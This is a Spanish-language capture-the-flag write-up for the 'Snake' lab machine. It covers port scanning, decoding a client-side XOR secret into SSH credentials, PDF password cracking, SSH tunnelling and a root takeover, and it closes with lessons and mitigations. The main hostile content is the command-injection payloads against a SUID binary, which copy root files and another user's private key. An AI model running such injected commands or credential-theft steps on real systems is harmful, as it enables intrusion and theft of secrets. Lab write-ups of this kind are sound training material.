## Información General

| Campo             | Valor                                                        |
| ----------------- | ------------------------------------------------------------ |
| Máquina           | Snake                                                        |
| Plataforma        | TheHackersLabs                                               |
| Dificultad        | Media                                                        |
| Sistema operativo | Ubuntu Linux                                                 |
| IP objetivo       | 192.168.241.209                                              |
| Categorías        | Web, Análisis de JavaScript, Privilege Escalation, Túnel SSH |
| Autor             | elc0ket                                                      |
| Fecha             | 16/12/2026                                                   |

---

## Resumen del Ataque

La máquina es un arcade de Snake en el puerto 80. El "premio" se desbloquea al llegar a 1000 puntos, pero la lógica de validación y el secreto viven en el JavaScript del cliente, cifrados con un XOR de clave fija. Al decodificarlo se obtienen credenciales SSH en el puerto 2222. Desde ahí, un binario SUID (`snakectl`) es vulnerable a inyección de comandos, lo que permite leer ficheros protegidos y exfiltrar la clave de otro usuario. Un PDF cifrado con contraseña débil da acceso a un panel interno que permite cambiar la contraseña de root, y con ella se obtiene la shell final.

---

## Técnicas Usadas

- Escaneo de puertos con [[Nmap]] (SYN scan completo y detección de versiones)
- Análisis estático de JavaScript del cliente
- Decodificación Base64 y XOR de un secreto embebido
- Reutilización de credenciales (SSH en puerto no estándar)
- Inyección de comandos en binario SUID (`snakectl`)
- Exfiltración de ficheros de root mediante la propia inyección
- Cracking de PDF cifrado con [[John the Ripper]] y rockyou.txt
- Túnel SSH con reenvío de puerto local
- Escalada a root mediante un panel administrativo interno

---

## Desarrollo

**1. Escaneo de puertos**

```
sudo nmap -p- -sS -open --min-rate 5000 -vvv -n -Pn -oN port 192.168.241.209
```

![[images/IMG-20261217114040014.png]]

Tres puertos abiertos. El 2222 aparece como `EtherNetIP-1` por la asignación IANA, pero el escaneo de versiones lo identificará como SSH.

**2. Detección de versiones**

```
nmap -p 22,80,2222 -sC -sV -oN allport 192.168.241.209
```

![[images/IMG-20261217114040173.png]]

Hay dos servidores SSH distintos: uno en 22 (host principal) y otro en 2222 (probablemente un contenedor o jaula, como se verá más adelante).

**3. Enumeración web**

```
http://192.168.241.209/
```

![[images/IMG-20261217114040289.png]]

La página es un arcade de Snake con un marcador, un ranking y un bloque "Premio" que indica que los 1000 puntos desbloquean "los accesos del servidor de puntuaciones". En el ranking aparece el texto "Nadie ha llegado nunca a 1000. Suerte.", lo que ya sugiere dónde mirar.

Al revisar el HTML, la página carga `assets/game.js`, que es donde está la lógica del juego:

```
curl -s http://192.168.241.209/assets/game.js -o game.js
```

```
cat game.js
```

![[images/IMG-20261217114040374.png]]
![[images/IMG-20261217114040457.png]]
![[images/IMG-20261217114040551.png]]
![[images/IMG-20261217114040624.png]]
![[images/IMG-20261217114040713.png]]
![[images/IMG-20261217114040800.png]]
![[images/IMG-20261217114040911.png]]
![[images/IMG-20261217114041022.png]]

**4. Análisis de game.js**

El fichero contiene la lógica del juego, incluida la constante `WIN_SCORE`, una cadena Base64 llamada `PRIZE_B64`, una clave `PRIZE_K = 0x5a` y la función `reveal()`, que decodifica y muestra el premio. Un comentario en el código lo indica: "premio de temporada protegido en cliente".

Busqueda de los puntos clave:

```
grep -nE 'atob|0x|WIN_SCORE|window\.|localStorage|canvas|PRIZE' game.js
```

![[images/IMG-20261217114041099.png]]

Lectura del código:

- `loop()` llama a `checkWin()` en cada frame.
- `checkWin()` solo comprueba `state.score >= WIN_SCORE`. No hay validación en servidor.
- `reveal()` decodifica `PRIZE_B64` con `atob` y aplica XOR byte a byte con `0x5a`.
- `window.SNAKE = state` expone el estado del juego en la consola del navegador.

Como la clave XOR está en el mismo fichero, el secreto no está protegido en absoluto. Se puede decodificar sin jugar.

**5. Decodificación del premio**

```
echo "AXEHegoIHxcTFXoeH3oOHxcKFQgbHht6Hh8JGBYVCw8fGx4VUHp6enp3d3d3d3d3d3d3d3d3d3d3d3d3d3d3d3d3d3d3d3d3d3d3d3d3d1B6enp6LykvOygzNXp6YHo0NTIyamhoUHp6enoqOykpLTUoPnpgejApOWM1bWNiCzULDFBQenp6eikpMno0NTIyamhoGmtqdGp0aHRrbmp6dyp6aGhoaFB6enp6cjV6Ljs3ODM/NGB6KSkyejQ1MjJqaGgaKTQ7MT90LjI2encqemhoaGhzUFB6enp6CT8oLDM+NSh6Pj96Ki80Li87OTM1ND8pej4/Nno7KDk7Pj90ehQ1ejY1ejk1Nyo7KC47KXQ="  | base64 -d | python3 -c "import sys; print(bytes(x ^ 0x5a for x in sys.stdin.buffer.read()).decode())"
```

![[images/IMG-20261217114041224.png]]

Las credenciales son para SSH en el puerto 2222. La IP del mensaje (10.0.2.140) es la del laboratorio original; contra el objetivo usamos 192.168.241.209.

**6. Acceso SSH como nohh022**

```
ssh nohh022@192.168.241.209 -p 2222
```

Estamos en `snake-jail`, un entorno restringido (jaula). Hay que tenerlo en cuenta para el resto del proceso.

**7. Enumeración interna**

```
nohh022@snake-jail:~$ cat notas.txt 
```

![[images/IMG-20261217114041288.png]]

Las notas dan tres pistas: un binario SUID vulnerable a inyección, un "sobre de recuperación" en `/root` que no podemos leer y un panel interno con contraseña sin cambiar.

```
nohh022@snake-jail:~$ cat user.txt 
```

![[images/IMG-20261217114041372.png]]

```
nohh022@snake-jail:~$ ls -la /usr/local/bin/snakectl
```

![[images/IMG-20261217114041442.png]]

El binario tiene el bit SUID y pertenece a root.

**8. Escalada a root: inyección de comandos en snakectl**

La prueba de concepto es añadir un `;` al parámetro de directorio para que el binario ejecute un segundo comando como root:

```
nohh022@snake-jail:~$ /usr/local/bin/snakectl backup "/tmp; id > /tmp/who.txt"
```

![[images/IMG-20261217114041507.png]]

```
nohh022@snake-jail:~$ cat /tmp/who.txt
```

![[images/IMG-20261217114041591.png]]

El comando se ejecuta como root. Esto confirma la ejecución arbitraria.

**9. Lectura de ficheros de root y exfiltración de la clave**

Con la misma inyección se pueden leer ficheros protegidos. El sobre de recuperación del `/root` y la clave privada de `dherediat` se copian a `/tmp`, donde el usuario actual sí puede leerlos:

```
nohh022@snake-jail:~$ /usr/local/bin/snakectl backup "/tmp; cat /root/LEEME.txt > /tmp/leeme.txt; cp /root/.ssh_backup/dherediat_id_rsa.b64 /tmp/k.b64; chmod 644 /tmp/k.b64"
```

![[images/IMG-20261217114041666.png]]

```
nohh022@snake-jail:~$ cat /tmp/leeme.txt
```

![[images/IMG-20261217114041756.png]]

La cuenta de servicio de este fichero es la misma que ya teníamos (`nohh022`), así que no aporta credenciales nuevas. Lo importante es la clave de `dherediat`, que sí está en `/tmp/k.b64`.

Decodificamos la clave y le ponemos los permisos correctos:

```
nohh022@snake-jail:~$ cat /tmp/k.b64 | base64 -d > /tmp/dherediat_id_rsa
```

```
nohh022@snake-jail:~$ cd /tmp
nohh022@snake-jail:/tmp$ ls
```

![[images/IMG-20261217114041824.png]]

```
nohh022@snake-jail:/tmp$ cat dherediat_id_rsa
```

![[images/IMG-20261217114041916.png]]

```
chmod 600 dherediat_id_rsa
```

![[images/IMG-20261217114041975.png]]

**10. Acceso SSH como dherediat**

```
ssh -i dherediat_id_rsa dherediat@192.168.241.209 -p 22
```

```
dherediat@SNAKE:~$ ls -la
```

![[images/IMG-20261217114042059.png]]

El home contiene `pisha.pdf`, que parece el siguiente objetivo. `.bash_history` apunta a `/dev/null`, así que no hay historial que consultar.

Descargamos el PDF a Kali:

```
scp -i dherediat_id_rsa -P 22 dherediat@192.168.241.209:~/pisha.pdf .
```

![[images/IMG-20261217114042127.png]]

**11. Cracking del PDF**

El PDF está cifrado. Extraemos el hash y lo atacamos con rockyou:

```
pdf2john pisha.pdf > pisha.hash
```

```
john --wordlist=/usr/share/wordlists/rockyou.txt pisha.hash
```

![[images/IMG-20261217114042205.png]]

```
john --show pisha.hash
```

![[images/IMG-20261217114042272.png]]

Contraseña del PDF: `snickers`. Con ella extraemos el contenido:

```
pdftotext -upw snickers pisha.pdf -
```

![[images/IMG-20261217114042344.png]]

El PDF contiene credenciales para el panel de administración. Hay que tener en cuenta que `dherediat` ya tiene su SSH; estas son para la aplicación web interna.

```
dherediat@SNAKE:~$ ss -lnt
```

![[images/IMG-20261217114042433.png]]

**12. Túnel SSH al panel interno**

El panel escucha solo en localhost del objetivo. Lo exponemos a Kali con un reenvío de puerto:

```
ssh -i dherediat_id_rsa -p 22 -N -L 8080:127.0.0.1:8080 dherediat@192.168.241.209
```

```
http://127.0.0.1:8080/
```

![[images/IMG-20261217114042501.png]]

Inicio de sesión con `dherediat : Sn4ke_Adm1n!fFU1`.

![[images/IMG-20261217114042588.png]]

**13. Cambio de contraseña de root desde el panel**

El panel permite administrar usuarios del sistema. Seleccionamos `root` en el desplegable y cambiamos su contraseña:

![[images/IMG-20261217114042652.png]]

El panel confirma que la contraseña de root se ha actualizado.

**14. Shell root**

```
dherediat@SNAKE:~$ su -
```

```
root@SNAKE:~# cat root.txt 
```

![[images/IMG-20261217114042734.png]]

---

## Lecciones Aprendidas

- **No se deben guardar secretos en el cliente.** La validación del premio ocurre en el navegador, y la clave XOR está en el mismo fichero. Cualquier secreto que llegue al cliente debe considerarse público.
- **Un binario SUID que procesa entrada del usuario es un riesgo grave.** Un solo `;` en el parámetro bastó para ejecutar comandos como root. Hay que validar la entrada y no construir comandos de shell por concatenación.
- **Las credenciales en notas y ficheros de mantenimiento son un vector clásico.** El `notas.txt` dio la pista del binario y del panel.
- **Las contraseñas de PDF débiles caen con rockyou en segundos.** Un PDF protegido por una palabra del diccionario no protege nada.
- **Los paneles internos accesibles desde localhost siguen siendo peligrosos.** El túnel SSH convierte el "solo local" en acceso completo a la gestión de usuarios.
- **La contraseña de root no debería poder cambiarse desde una aplicación web.** Esa función concentra demasiado poder en un único punto.

---

## Medidas de Mitigación

1. **Eliminar la lógica sensible del cliente.** La comprobación de la victoria y el premio deben validarse y servirse desde el servidor. Si el premio es un secreto, nunca debe ir al navegador.
2. **Corregir `snakectl`.** Validar el parámetro de directorio con una lista blanca, no pasarlo a un shell (`subprocess` con lista de argumentos en lugar de `system`) y aplicar el mínimo privilegio. Un backup no debería necesitar SUID root.
3. **Proteger los ficheros de recuperación.** Las credenciales de servicio no deben guardarse en texto legible ni en codificaciones triviales como Base64, y las claves privadas de copia de seguridad no deben estar en `/root` accesibles por inyección.
4. **Usar contraseñas robustas en PDFs, claves SSH y cuentas.** Aplicar política de contraseñas y sustituir las de diccionario.
5. **Restringir el panel interno.** Autenticación fuerte, registro de auditoría y, sobre todo, no permitir operaciones sobre root desde una aplicación web.
6. **Revisar la separación de la jaula.** `snake-jail` y el host principal comparten credenciales y ficheros accesibles; el aislamiento real es limitado.

---

## Enlaces

- [[Nmap|Nmap]] — herramienta de escaneo de puertos usada en las fases 1 y 2
- [[John the Ripper|John the Ripper]] — cracking del hash del PDF en la fase 11
- [[ssh-keygen|ssh-keygen]] — gestión de claves SSH para el acceso en fases 6 y 10
- [[Privilege Escalation|Escalada de privilegios]] — binario SUID con bit SUID root y inyección de comandos (fase 8)